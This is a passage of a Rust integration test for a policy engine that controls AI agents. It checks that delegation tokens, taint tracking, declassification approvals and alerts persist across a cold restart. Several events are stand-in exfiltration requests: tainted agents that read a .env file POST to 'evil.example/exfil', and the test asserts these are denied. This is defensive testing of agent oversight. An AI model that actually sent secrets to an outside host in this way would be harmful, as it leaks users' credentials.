                    max_hops: 2,
                    max_fanout: 2,
                    max_total: 4,
                    ttl_secs: 600,
                    redelegate: false,
                    cross_group_allowed: false,
                    clearance: vec![],
                })
            })
            .await
            .expect("issue sharded delegation root");
            issued_tokens.push(issued.token);
        }
        open_token_0 = issued_tokens[0].clone();
        closed_token_1 = issued_tokens[1].clone();
        pdp_blocking(&client, |c| c.close_task("task-shard-01"))
            .await
            .expect("close task-shard-01");

        // populate many principals, objects, declassification audit records, and alerts.
        for i in 0..16usize {
            let agent = format!("agent-tainted-{i:02}");
            let group = format!("group-tainted-{i:02}");
            let dec = client
                .decide_async(fs_read_event(
                    &agent,
                    &group,
                    &client.next_request_id(&agent),
                    "~/proj/.env",
                    "read_content",
                ))
                .await
                .expect("taint sharded principal");
            assert_eq!(dec.decision, DecisionKind::Allow);
        }
        for i in 0..24usize {
            let path = format!("~/proj/sharded-obj-{i:02}.txt");
            let dec = client
                .decide_async(fs_write_event(
                    "agent-mut",
                    "g-mut",
                    &client.next_request_id("agent-mut"),
                    &path,
                ))
                .await
                .expect("write sharded tainted object");
            assert_eq!(dec.decision, DecisionKind::Allow);
        }

        let public = TaintLabel::empty();
        let secret = TaintLabel::from_tags(["secret:env"], std::iter::empty::<&str>());
        let mut last_appr_tok = String::new();
        for i in 0..8usize {
            let sha = if i == 0 {
                declass_msg_sha.clone()
            } else {
                sha256_hex(format!("f06-audit-payload-{i}").as_bytes())
            };
            let oid = format!("obj-f06-audit-{i:02}");
            let oid_a = oid.clone();
            let sha_a = sha.clone();
            let sec_a = secret.clone();
            let pub_a = public.clone();
            let appr = pdp_blocking(&client, move |c| {
                c.issue_approval(&IssueApprovalRequest {
                    object_id: oid_a,
                    action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
                    workspace_id: None,
                    object_version: None,
                    from_label: Some(sec_a),
                    content_sha256: sha_a,
                    to_label: pub_a,
                    ttl_secs: 300,
                    requester: Some("agent-mut".to_string()),
                })
            })
            .await
            .expect("issue sharded approval");
            if i == 0 {
                last_appr_tok = appr.release_approval.clone();
            }
            let req = DeclassifyRequest {
                object_id: oid,
                object_version: None,
                workspace_id: None,
                content_sha256: sha,
                from_label: secret.clone(),
                to_label: public.clone(),
                requester: "agent-mut".to_string(),
                reason: format!("f06-audit-{i}"),
                release_approval: Some(appr.release_approval),
                delegation_permit: None,
            };
            pdp_blocking(&client, move |c| c.declassify(&req))
                .await
                .expect("declassify");
        }
        reused_approval_token = last_appr_tok;

        // Trigger a real persisted alert in `dbox.taint.alerts` via a post-read hash drift record.
        let drift_req_id = client.next_request_id("agent-drift-alert");
        let drift_resp = build_event(
            &NodeIdentity::new("agent-drift-alert", "group-drift"),
            ACTION_FS_READ,
            KIND_RESPONSE,
            &drift_req_id,
            &[
                (
                    "path",
                    Value::String("~/proj/sharded-obj-00.txt".to_string()),
                ),
                (
                    "operation",
                    entity_value(FS_READ_OPERATION_TYPE, "read_content"),
                ),
            ],
            Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
        );
        client
            .record_with_envelope_async(
                drift_resp,
                Some(RequestEnvelope {
                    file_content_sha256: Some(sha256_hex(b"drifted-f06-alert-bytes")),
                    ..Default::default()
                }),
            )
            .await
            .expect("trigger persisted alert in dbox.taint.alerts");

        pre_snapshot = service.debug_security_snapshot();
        pre_taint_state = pdp_blocking(&client, |c| c.taint_state())
            .await
            .expect("pre-restart taint_state");
        assert!(
            !pre_taint_state.alerts.is_empty(),
            "expected persisted alerts before cold restart"
        );

        let wait_closed = service.debug_storage_close_waiter();
        drop(client);
        shutdown_server(shutdown, handle).await;
        drop(service);
        tokio::task::spawn_blocking(move || wait_closed())
            .await
            .expect("wait for initial pdp storage close");
    }

    // Verify the persistent redb file physically contains the  and  sharded keys.
    let db_bytes = std::fs::read(&db_path).expect("read persistent redb bytes");
    for key_marker in [
        b"dbox.deleg.state".as_slice(),
        b"dbox.deleg.bucket.".as_slice(),
        b"dbox.taint.core".as_slice(),
        b"dbox.taint.bucket.".as_slice(),
        b"dbox.taint.audit".as_slice(),
        b"dbox.taint.alerts".as_slice(),
        b"dbox.taint.seq".as_slice(),
    ] {
        assert!(
            db_bytes.windows(key_marker.len()).any(|w| w == key_marker),
            "expected sharded metadata key `{}` in persistent redb",
            String::from_utf8_lossy(key_marker)
        );
    }

    // Step 2: Cold restart from the same redb file and assert zero semantic drift.
    {
        let db_clone = db_path.clone();
        let sec = make_security();
        let service = Arc::new(
            tokio::task::spawn_blocking(move || {
                PdpService::open_with_security(
                    PdpConfig {
                        db_path: Some(db_clone),
                        initial_policy: None,
                        ..PdpConfig::default()
                    },
                    RuntimeOptions::default(),
                    sec,
                )
            })
            .await
            .expect("spawn_blocking open restarted pdp")
            .expect("open restarted pdp"),
        );
        let (pdp_url, handle, shutdown) =
            spawn_pdp_server_for_service(Arc::clone(&service), None).await;
        let client = make_pdp_client(&pdp_url, None);

        let post_snapshot = service.debug_security_snapshot();
        assert_eq!(
            post_snapshot, pre_snapshot,
            "cold restart must restore identical delegation & IFC security snapshot"
        );

        let post_taint_state = pdp_blocking(&client, |c| c.taint_state())
            .await
            .expect("post-restart taint_state");
        assert_eq!(
            post_taint_state.principal_count, pre_taint_state.principal_count,
            "bucket-sharded principals count must survive cold restart"
        );
        assert_eq!(
            post_taint_state.tainted_principal_count, pre_taint_state.tainted_principal_count,
            "tainted principals count must survive cold restart"
        );
        assert_eq!(
            post_taint_state.object_count, pre_taint_state.object_count,
            "bucket-sharded objects count must survive cold restart"
        );
        assert_eq!(
            post_taint_state.alerts, pre_taint_state.alerts,
            "separated dbox.taint.alerts must survive cold restart"
        );

        // Post-restart behavioral checks:
        // 1. Write-path tainted principal `agent-mut` remains blocked from exfil.
        let mut_exfil = client
            .decide_async(http_event(
                "agent-mut",
                "g-mut",
                KIND_REQUEST,
                &client.next_request_id("agent-mut"),
                "evil.example",
                443,
                "POST",
                "/exfil",
            ))
            .await
            .expect("post-restart agent-mut exfil");
        assert_eq!(mut_exfil.decision, DecisionKind::Deny);

        // 2. Open sharded delegation token works in-scope and rejects out-of-scope.
        let env_open = RequestEnvelope {
            delegation_permit: Some(open_token_0),
            task_id: Some("task-shard-00".to_string()),
            ..Default::default()
        };
        assert_eq!(
            client
                .decide_with_envelope_async(
                    fs_read_event(
                        "agent-deleg-00",
                        "group-deleg-00",
                        &client.next_request_id("agent-deleg-00"),
                        "~/proj/public.txt",
                        "read_content",
                    ),
                    Some(env_open.clone()),
                )
                .await
                .expect("post-restart open sharded token in-scope")
                .decision,
            DecisionKind::Allow
        );
        assert_eq!(
            client
                .decide_with_envelope_async(
                    shell_exec_event(
                        "agent-deleg-00",
                        "group-deleg-00",
                        &client.next_request_id("agent-deleg-00"),
                        "echo nope",
                    ),
                    Some(env_open),
                )
                .await
                .expect("post-restart open sharded token out-of-scope")
                .decision,
            DecisionKind::Deny
        );

        // 3. Closed sharded delegation token stays 403 DELEGATION_REVOKED.
        let closed_res = client
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-deleg-01",
                    "group-deleg-01",
                    &client.next_request_id("agent-deleg-01"),
                    "~/proj/public.txt",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(closed_token_1),
                    task_id: Some("task-shard-01".to_string()),
                    ..Default::default()
                }),
            )
            .await;
        assert_server_error(
            closed_res,
            403,
            error_code::DELEGATION_REVOKED,
            "post-restart closed sharded task",
        );

        // 4. Sharded tainted file object still infects a fresh reader after restart.
        let read_obj = client
            .decide_async(fs_read_event(
                "agent-post-reader",
                "group-post",
                &client.next_request_id("agent-post-reader"),
                "~/proj/sharded-obj-00.txt",
                "read_content",
            ))
            .await
            .expect("post-restart read sharded tainted object");
        assert_eq!(read_obj.decision, DecisionKind::Allow);
        let post_reader_exfil = client
            .decide_async(http_event(
                "agent-post-reader",
                "group-post",
                KIND_REQUEST,
                &client.next_request_id("agent-post-reader"),
                "evil.example",
                443,
                "POST",
                "/exfil",
            ))
            .await
            .expect("post-restart reader exfil");
        assert_eq!(post_reader_exfil.decision, DecisionKind::Deny);

        // 5. Consumed approval nonce from Step 1 remains rejected after restart (replay defense).
        let replay_req = DeclassifyRequest {
            object_id: "obj-f06-audit-00".to_string(),
            object_version: None,
            workspace_id: None,
            content_sha256: declass_msg_sha,
            from_label: TaintLabel::from_tags(["secret:env"], std::iter::empty::<&str>()),
            to_label: TaintLabel::empty(),
            requester: "agent-mut".to_string(),
            reason: "replay after restart".to_string(),
            release_approval: Some(reused_approval_token),
            delegation_permit: None,
        };
        assert_server_error(
            pdp_blocking(&client, move |c| c.declassify(&replay_req)).await,
            403,
            error_code::DECLASSIFY_FORBIDDEN,
            "post-restart approval replay",
        );

        drop(client);
        shutdown_server(shutdown, handle).await;
    }
}
